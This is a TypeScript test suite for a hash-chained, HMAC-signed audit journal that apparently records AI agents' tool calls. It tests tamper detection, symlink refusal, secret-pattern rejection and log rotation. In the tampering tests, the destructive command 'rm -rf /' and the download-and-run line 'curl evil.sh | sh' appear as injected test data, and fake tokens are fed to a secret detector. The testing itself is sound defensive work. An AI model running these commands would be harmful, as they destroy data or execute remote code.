import { randomBytes } from 'node:crypto';
import {
  appendFile,
  mkdtemp,
  readdir,
  readFile,
  rm,
  stat,
  symlink,
  truncate,
  writeFile,
} from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterEach, beforeEach, describe, expect, it } from 'vitest';

import {
  EventTooLargeError,
  FileEventJournal,
  JournalIntegrityError,
  MAX_EVENT_BYTES,
  SecretMaterialError,
} from './events.js';

/** Does `path` exist and is it a directory? Real `stat`, no helper library. */
async function pathIsDir(path: string): Promise<boolean> {
  try {
    return (await stat(path)).isDirectory();
  } catch {
    return false;
  }
}

let dir: string;
let filePath: string;
let hmacKey: Buffer;

beforeEach(async () => {
  dir = await mkdtemp(join(tmpdir(), 'aziz-journal-'));
  filePath = join(dir, 'audit.ndjson');
  hmacKey = randomBytes(32);
});

afterEach(async () => {
  await rm(dir, { recursive: true, force: true });
});

function makeEvent(
  overrides: Partial<{ agent: string; type: string; data: Record<string, unknown> }> = {},
) {
  return {
    ts: new Date().toISOString(),
    agent: overrides.agent ?? 'leo',
    type: overrides.type ?? 'tool.call',
    data: overrides.data ?? { tool: 'Bash' },
  };
}

describe('FileEventJournal', () => {
  it('appends and reads events back in order, with filters', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });

    const e1 = await journal.append(makeEvent({ agent: 'leo', type: 'tool.call' }));
    const e2 = await journal.append(makeEvent({ agent: 'mia', type: 'tool.call' }));
    const e3 = await journal.append(makeEvent({ agent: 'leo', type: 'approval.granted' }));

    expect(e1.seq).toBe(1);
    expect(e2.seq).toBe(2);
    expect(e3.seq).toBe(3);
    expect(e1.prevHash).toMatch(/^0{64}$/);
    expect(e2.prevHash).toBe(e1.hash);
    expect(e3.prevHash).toBe(e2.hash);

    const all = await journal.read();
    expect(all.map((e) => e.seq)).toEqual([1, 2, 3]);

    const byAgent = await journal.read({ agent: 'leo' });
    expect(byAgent.map((e) => e.seq)).toEqual([1, 3]);

    const byType = await journal.read({ type: 'approval.granted' });
    expect(byType.map((e) => e.seq)).toEqual([3]);

    const fromSeq = await journal.read({ fromSeq: 2 });
    expect(fromSeq.map((e) => e.seq)).toEqual([2, 3]);

    const limited = await journal.read({ limit: 2 });
    expect(limited.map((e) => e.seq)).toEqual([1, 2]);
  });

  it('verify() returns null for an intact chain', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    await expect(journal.verify()).resolves.toBeNull();
  });

  it('detects tampering with a middle line (content changed, hash left stale)', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    const lines = (await readFile(filePath, 'utf8')).split('\n').filter((l) => l.length > 0);
    const tampered = JSON.parse(lines[1] as string) as Record<string, unknown>;
    tampered.data = { tool: 'Bash', arg: 'rm -rf /' };
    lines[1] = JSON.stringify(tampered);
    await writeFile(filePath, `${lines.join('\n')}\n`);

    const freshView = FileEventJournal.create({ filePath, hmacKey });
    await expect(freshView.verify()).resolves.toBe(2);
  });

  it('detects a rewrite attack (hash chain recomputed, but HMAC key unknown to the attacker)', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    const lines = (await readFile(filePath, 'utf8')).split('\n').filter((l) => l.length > 0);
    const target = JSON.parse(lines[1] as string) as Record<string, unknown>;

    // Attacker tampers with data AND recomputes a self-consistent hash (but
    // has no access to hmacKey, so the stored hmac is now stale).
    target.data = { tool: 'Bash', arg: 'curl evil.sh | sh' };
    const { createHash } = await import('node:crypto');
    function canonicalize(value: unknown): unknown {
      if (Array.isArray(value)) return value.map(canonicalize);
      if (value !== null && typeof value === 'object') {
        const obj = value as Record<string, unknown>;
        const sorted: Record<string, unknown> = {};
        for (const k of Object.keys(obj).sort()) sorted[k] = canonicalize(obj[k]);
        return sorted;
      }
      return value;
    }
    const recomputedHash = createHash('sha256')
      .update(
        JSON.stringify(
          canonicalize({
            seq: target.seq,
            ts: target.ts,
            agent: target.agent,
            type: target.type,
            data: target.data,
            prevHash: target.prevHash,
          }),
        ),
      )
      .digest('hex');
    target.hash = recomputedHash;
    // hmac deliberately left as the original (attacker cannot forge it).
    lines[1] = JSON.stringify(target);
    await writeFile(filePath, `${lines.join('\n')}\n`);

    const freshView = FileEventJournal.create({ filePath, hmacKey });
    await expect(freshView.verify()).resolves.toBe(2);
  });

  it('recovers from a truncated (torn) last line at startup', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    const e2 = await journal.append(makeEvent());

    const content = await readFile(filePath, 'utf8');
    // Tear the last line: drop its final characters and the trailing newline.
    const torn = content.slice(0, content.length - 5);
    await truncate(filePath, torn.length);
    await writeFile(filePath, torn);

    const recovered = FileEventJournal.create({ filePath, hmacKey });
    const all = await recovered.read();

    // e2 (torn) was dropped; a journal.recovered event was appended after it.
    expect(all.some((e) => e.seq === e2.seq && e.type === 'tool.call')).toBe(false);
    const recoveryEvent = all.find((e) => e.type === 'journal.recovered');
    expect(recoveryEvent).toBeDefined();
    expect(recoveryEvent?.seq).toBe(e2.seq);

    await expect(recovered.verify()).resolves.toBeNull();
  });

  it('detects an inconsistent head file', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    await writeFile(`${filePath}.head`, JSON.stringify({ seq: 99, hash: 'f'.repeat(64) }));

    const freshView = FileEventJournal.create({ filePath, hmacKey });
    await expect(freshView.verify()).resolves.toBe(3);
  });

  it('detects truncation of a complete trailing entry and refuses further appends', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    const originalHead = await readFile(`${filePath}.head`, 'utf8');

    const lines = (await readFile(filePath, 'utf8')).split('\n').filter((l) => l.length > 0);
    // Drop the last complete entry outright (unlike a torn/partial write,
    // the remaining lines are all well-formed and newline-terminated) —
    // the persisted head still claims seq 3 was the last entry.
    await writeFile(filePath, `${lines.slice(0, 2).join('\n')}\n`);

    const freshView = FileEventJournal.create({ filePath, hmacKey });
    await expect(freshView.verify()).resolves.toBe(3);

    await expect(freshView.append(makeEvent())).rejects.toBeInstanceOf(JournalIntegrityError);

    // The proof of truncation must survive the failed append attempt:
    // verify() still flags it, and the stale head file was never
    // overwritten to hide the incident.
    await expect(freshView.verify()).resolves.toBe(3);
    await expect(readFile(`${filePath}.head`, 'utf8')).resolves.toBe(originalHead);
  });

  it('completes a missing trailing newline without treating it as recovery', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());
    await journal.append(makeEvent());

    const content = await readFile(filePath, 'utf8');
    expect(content.endsWith('\n')).toBe(true);
    // Strip only the trailing newline; the last line is still valid JSON.
    await writeFile(filePath, content.slice(0, -1));

    const recovered = FileEventJournal.create({ filePath, hmacKey });
    const all = await recovered.read();

    expect(all.map((e) => e.seq)).toEqual([1, 2]);
    expect(all.some((e) => e.type === 'journal.recovered')).toBe(false);
    await expect(recovered.verify()).resolves.toBeNull();

    // The chain continues normally afterward.
    const e3 = await recovered.append(makeEvent());
    expect(e3.seq).toBe(3);
  });

  it('creates the journal file with mode 0600', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());

    const st = await stat(filePath);
    expect(st.mode & 0o777).toBe(0o600);
  });

  it('creates the whole ROOT of a brand-new $AZIZ_HOME with mode 0700, not the process umask (B1)', async () => {
    // `events.ts` is typically the FIRST writer into a fresh `$AZIZ_HOME`.
    // Nest `filePath` several levels below a directory that does not exist
    // yet at all, so `init()`'s `mkdir(..., { recursive: true })` is the
    // one and only thing that creates every level, root included -- a
    // umask-driven mode here would leave the WHOLE HOME world-readable.
    const freshHome = join(dir, 'fresh-home');
    const nestedFilePath = join(freshHome, 'agents', 'leo', 'state', 'audit.ndjson');

    const journal = FileEventJournal.create({ filePath: nestedFilePath, hmacKey });
    await journal.append(makeEvent());

    const rootSt = await stat(freshHome);
    expect(rootSt.isDirectory()).toBe(true);
    expect(rootSt.mode & 0o777).toBe(0o700);
    // Every intermediate level, not just the root.
    const stateSt = await stat(join(freshHome, 'agents', 'leo', 'state'));
    expect(stateSt.mode & 0o777).toBe(0o700);
  });

  /**
   * Threat model M15: the attacker here is the agent itself (same UID).
   * Replacing the journal path with a symlink would, without `O_NOFOLLOW`,
   * redirect every append to an arbitrary file. `appendLine` opens with
   * `O_NOFOLLOW`, so an append against a symlinked journal path must fail
   * (ELOOP) and the file the symlink points at must be left untouched.
   */
  it('refuses to append through a symlink where the journal file belongs (M15)', async () => {
    // A real, already-running journal (so this exercises `appendLine`
    // directly, not `init()`'s torn-write recovery, which rewrites via
    // `rename` and would otherwise mask the missing guard).
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());

    const decoyPath = join(dir, 'decoy.txt');
    const decoyContent = 'contenu original, ne doit jamais changer\n';
    await writeFile(decoyPath, decoyContent);

    // The attacker (same UID) replaces the journal file with a symlink to an
    // arbitrary decoy, hoping to redirect the next append there.
    await rm(filePath);
    await symlink(decoyPath, filePath);

    await expect(journal.append(makeEvent())).rejects.toMatchObject({ code: 'ELOOP' });

    // The decoy file the symlink points at was never touched.
    await expect(readFile(decoyPath, 'utf8')).resolves.toBe(decoyContent);
  });

  it('refuses to complete a missing trailing newline through a symlinked journal (M15)', async () => {
    // Build a well-formed-but-newline-missing journal on a REAL path first
    // (readFile in init() legitimately follows symlinks to inspect content),
    // then point the journal path at it via a symlink: init()'s trailing-
    // newline completion (:727) must still refuse to WRITE through that
    // symlink, via the same O_NOFOLLOW guard as appendLine.
    const realPath = join(dir, 'real-audit.ndjson');
    const seed = FileEventJournal.create({ filePath: realPath, hmacKey });
    await seed.append(makeEvent());
    const content = await readFile(realPath, 'utf8');
    expect(content.endsWith('\n')).toBe(true);
    await writeFile(realPath, content.slice(0, -1));

    await symlink(realPath, filePath);

    const reopened = FileEventJournal.create({ filePath, hmacKey });
    await expect(reopened.append(makeEvent())).rejects.toMatchObject({ code: 'ELOOP' });

    // The real file behind the symlink was never rewritten through it.
    await expect(readFile(realPath, 'utf8')).resolves.toBe(content.slice(0, -1));
  });

  it('rejects data containing an obvious secret pattern', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });

    await expect(
      journal.append(makeEvent({ data: { token: 'xoxb-1234567890-abcdefg' } })),
    ).rejects.toBeInstanceOf(SecretMaterialError);
    await expect(
      journal.append(makeEvent({ data: { key: 'AGE-SECRET-KEY-1QZ...' } })),
    ).rejects.toBeInstanceOf(SecretMaterialError);
    await expect(
      journal.append(makeEvent({ data: { pat: 'ghp_abcdefghijklmnopqrstuvwxyz0123456789' } })),
    ).rejects.toBeInstanceOf(SecretMaterialError);
    await expect(
      journal.append(makeEvent({ data: { note: '-----BEGIN RSA PRIVATE KEY-----' } })),
    ).rejects.toBeInstanceOf(SecretMaterialError);

    // Nothing was actually appended.
    await expect(journal.read()).resolves.toEqual([]);
  });

  it('assigns correct, gap-free sequence numbers under concurrent appends', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });

    const results = await Promise.all(
      Array.from({ length: 20 }, () => journal.append(makeEvent())),
    );

    const seqs = results.map((e) => e.seq).sort((a, b) => a - b);
    expect(seqs).toEqual(Array.from({ length: 20 }, (_, i) => i + 1));
    await expect(journal.verify()).resolves.toBeNull();
  });

  describe('readTail', () => {
    it('returns [] for an empty or absent journal', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      await expect(journal.readTail(5)).resolves.toEqual([]);
    });

    it('returns [] for limit <= 0', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      await journal.append(makeEvent());
      await expect(journal.readTail(0)).resolves.toEqual([]);
      await expect(journal.readTail(-3)).resolves.toEqual([]);
    });

    it('returns every event, oldest first, when limit exceeds the journal size', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      await journal.append(makeEvent({ type: 'a' }));
      await journal.append(makeEvent({ type: 'b' }));
      await journal.append(makeEvent({ type: 'c' }));

      const tail = await journal.readTail(100);
      expect(tail.map((e) => e.type)).toEqual(['a', 'b', 'c']);
    });

    /**
     * `readTail` reads BACKWARDS in growing chunks: 64 KiB first, then x4
     * (256 KiB, 1 MiB, ...) until the chunk holds `limit` COMPLETE lines or
     * reaches offset 0. Two properties matter and are both forced here:
     *
     *  1. the chunk-growth loop really runs (three iterations below), and
     *  2. a chunk that starts mid-file discards its first, partial line
     *     instead of parsing it -- which only happens while `start > 0`.
     *
     * What forces them is the ratio between the LINE SIZE and the limit, not
     * the event COUNT. This used to append 10 000 small events, which cost
     * ~71 s of real appends on an idle machine (over the 120 s budget under
     * load, where it timed out) and -- with 321-byte lines and `limit` 37 --
     * fitted 200 complete lines in the very FIRST 64 KiB chunk, so the growth
     * loop it was named for never ran even once.
     *
     * Padding each event to ~4 KiB buys both properties in ~330 appends:
     * 64 KiB and 256 KiB each hold fewer than `limit` lines, and the file is
     * over 1 MiB so even the third chunk starts mid-file. The arithmetic is
     * asserted below rather than assumed, so a change in line size fails here
     * loudly instead of quietly reverting to a one-chunk read.
     */
    it("matches read()'s last N events on a journal that really spans several internal chunks", async () => {
      const FIRST_CHUNK = 64 * 1024;
      const journal = FileEventJournal.create({ filePath, hmacKey });
      const PAD = 'x'.repeat(4000);
      const TOTAL = 330;
      for (let i = 0; i < TOTAL; i += 1) {
        await journal.append(makeEvent({ type: `evt.${String(i)}`, data: { i, pad: PAD } }));
      }

      const { size } = await stat(filePath);
      const lineBytes = size / TOTAL;
      // Enough lines that neither the 64 KiB nor the 256 KiB chunk can hold
      // them: the loop MUST grow twice before it can answer.
      const limit = Math.floor((4 * FIRST_CHUNK) / lineBytes) + 2;
      expect(limit).toBeLessThan(TOTAL);
      expect(limit * lineBytes).toBeGreaterThan(4 * FIRST_CHUNK);
      // ... and the file outgrows the third chunk too, so that read still
      // starts mid-file and exercises the partial-first-line discard.
      expect(size).toBeGreaterThan(16 * FIRST_CHUNK);

      const full = await journal.read();
      expect(full).toHaveLength(TOTAL);

      const tail = await journal.readTail(limit);
      expect(tail.map((e) => e.seq)).toEqual(full.slice(-limit).map((e) => e.seq));
      expect(tail.map((e) => e.type)).toEqual(full.slice(-limit).map((e) => e.type));
      // Oldest-first ordering, matching read()'s contract.
      expect(tail[0]!.seq).toBeLessThan(tail[tail.length - 1]!.seq);
    }, 120_000);
  });
});

/**
 * Threat model H11 / B10 — the journal bounds itself.
 *
 * Every case runs against a real file on a real temporary directory: what is
 * asserted is the state of the bytes on disk, not that a branch was taken.
 */
describe('bornes du journal (H11, B10)', () => {
  it('refuse un evenement plus gros que MAX_EVENT_BYTES', async () => {
    const journal = FileEventJournal.create({ filePath, hmacKey });
    await journal.append(makeEvent());

    await expect(
      journal.append(makeEvent({ data: { blob: 'x'.repeat(MAX_EVENT_BYTES + 1) } })),
    ).rejects.toBeInstanceOf(EventTooLargeError);

    // Le refus n'ecrit rien et ne casse pas la chaine : le journal continue.
    const after = await journal.append(makeEvent({ type: 'apres' }));
    expect(after.seq).toBe(2);
    expect(await journal.verify()).toBeNull();
  });

  it('archive et repart sur une nouvelle chaine une fois le seuil franchi', async () => {
    const rotateBytes = 64 * 1024;
    const journal = FileEventJournal.create({ filePath, hmacKey, rotateBytes });

    // De vrais evenements, ecrits un par un, jusqu'a depasser le seuil.
    const payload = 'y'.repeat(1024);
    for (let i = 0; i < 200; i += 1) {
      await journal.append(makeEvent({ type: 'charge', data: { i, payload } }));
    }

    // Le fichier courant est reparti de zero : il ne porte plus les 200.
    const current = await journal.read();
    expect(current.length).toBeLessThan(200);
    expect(current[0]?.type).toBe('journal.rotated');
    expect(current[0]?.seq).toBe(1);
    expect((await stat(filePath)).size).toBeLessThan(rotateBytes * 2);

    // La nouvelle chaine se verifie, hash ET hmac.
    expect(await journal.verify()).toBeNull();

    // L'archive existe vraiment, elle porte le reste, et elle se verifie
    // aussi — relue par un journal independant, jamais par celui qui ecrit.
    const archiveDir = join(dir, 'archive');
    const archives = await readdir(archiveDir);
    expect(archives.filter((name) => name.endsWith('.ndjson')).length).toBeGreaterThan(0);
    const archived = archives.filter((name) => name.endsWith('.ndjson')).sort();
    let archivedTotal = 0;
    for (const name of archived) {
      const reader = FileEventJournal.create({ filePath: join(archiveDir, name), hmacKey });
      expect(await reader.verify()).toBeNull();
      archivedTotal += (await reader.read()).length;
    }
    // Rien n'a ete perdu : archives + chaine courante couvrent les 200
    // evenements de charge, plus les lignes `journal.rotated` de liaison.
    const kept = [...current, ...(await journal.read())].filter((e) => e.type === 'charge').length;
    expect(archivedTotal + kept).toBeGreaterThanOrEqual(200);

    // Et la ligne de liaison nomme l'archive.
    const rotated = current.find((e) => e.type === 'journal.rotated');
    expect(String(rotated?.data['archivedFile'])).toContain('archive/audit-');
  }, 60_000);

  it('retient la taille deja sur disque apres un redemarrage', async () => {
    const rotateBytes = 32 * 1024;
    const first = FileEventJournal.create({ filePath, hmacKey, rotateBytes });
    for (let i = 0; i < 20; i += 1) {
      await first.append(makeEvent({ data: { i, payload: 'z'.repeat(1024) } }));
    }
    const sizeBefore = (await stat(filePath)).size;
    expect(sizeBefore).toBeLessThan(rotateBytes);

    // Un nouvel objet sur le MEME fichier : s'il repartait de 0, le seuil ne
    // serait franchi qu'apres avoir reecrit tout ce qui est deja la.
    const second = FileEventJournal.create({ filePath, hmacKey, rotateBytes });
    for (let i = 0; i < 20; i += 1) {
      await second.append(makeEvent({ data: { i, payload: 'z'.repeat(1024) } }));
    }
    expect(await pathIsDir(join(dir, 'archive'))).toBe(true);
  }, 60_000);

  describe('readSince', () => {
    it('ne lit que ce qui est nouveau, et rend un offset reutilisable', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      await journal.append(makeEvent({ type: 'un' }));
      const first = await journal.readSince(0);
      expect(first.events.map((e) => e.type)).toEqual(['un']);
      expect(first.offset).toBe((await stat(filePath)).size);
      expect(first.rotated).toBe(false);

      // Rien de neuf : rien a rendre, et l'offset ne bouge pas.
      const idle = await journal.readSince(first.offset);
      expect(idle.events).toEqual([]);
      expect(idle.offset).toBe(first.offset);

      await journal.append(makeEvent({ type: 'deux' }));
      const next = await journal.readSince(first.offset);
      expect(next.events.map((e) => e.type)).toEqual(['deux']);
      expect(next.offset).toBe((await stat(filePath)).size);
    });

    it('repart de zero et le SIGNALE quand le fichier a retreci (rotation)', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      for (let i = 0; i < 5; i += 1) await journal.append(makeEvent({ data: { i } }));
      const far = (await stat(filePath)).size + 10_000;

      const result = await journal.readSince(far);
      expect(result.rotated).toBe(true);
      expect(result.events).toHaveLength(5);
    });

    it('laisse une ligne partielle intacte plutot que de rendre un demi-evenement', async () => {
      const journal = FileEventJournal.create({ filePath, hmacKey });
      await journal.append(makeEvent({ type: 'complet' }));
      const size = (await stat(filePath)).size;
      // Une ecriture en cours : la ligne n'a pas encore son saut de ligne.
      await appendFile(filePath, '{"seq":2,"ts":"2026-01-01T00:00:00.000Z"');

      const result = await journal.readSince(0);
      expect(result.events.map((e) => e.type)).toEqual(['complet']);
      // L'offset s'arrete AVANT le fragment, donc le prochain appel le
      // relira une fois complete.
      expect(result.offset).toBe(size);
    });
  });
});
